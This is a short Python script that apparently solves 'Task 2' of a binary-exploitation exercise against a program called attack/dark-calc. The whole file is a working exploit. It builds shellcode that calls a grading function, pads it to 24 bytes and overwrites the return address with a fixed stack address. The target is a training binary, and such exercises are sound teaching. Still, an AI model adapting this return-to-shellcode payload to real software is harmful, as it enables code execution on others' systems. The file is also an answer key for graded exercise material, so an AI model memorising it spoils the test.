#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

Return into shellcode placed on the fixed stack; it calls grade_eval(4).
"""
import sys
from struct import pack

stack = 0x721000800fd0           # input 的 expression 在固定栈上的地址
code = b"\x6a\x04\x5f"           # push 4; pop rdi
code += b"\xb8\x87\x1a\x40\x00"  # mov eax,0x401a87 (grade_eval)
code += b"\xff\xd0"              # call rax

payload = code.ljust(24, b"A") + pack("<Q", stack)
sys.stdout.buffer.write(payload)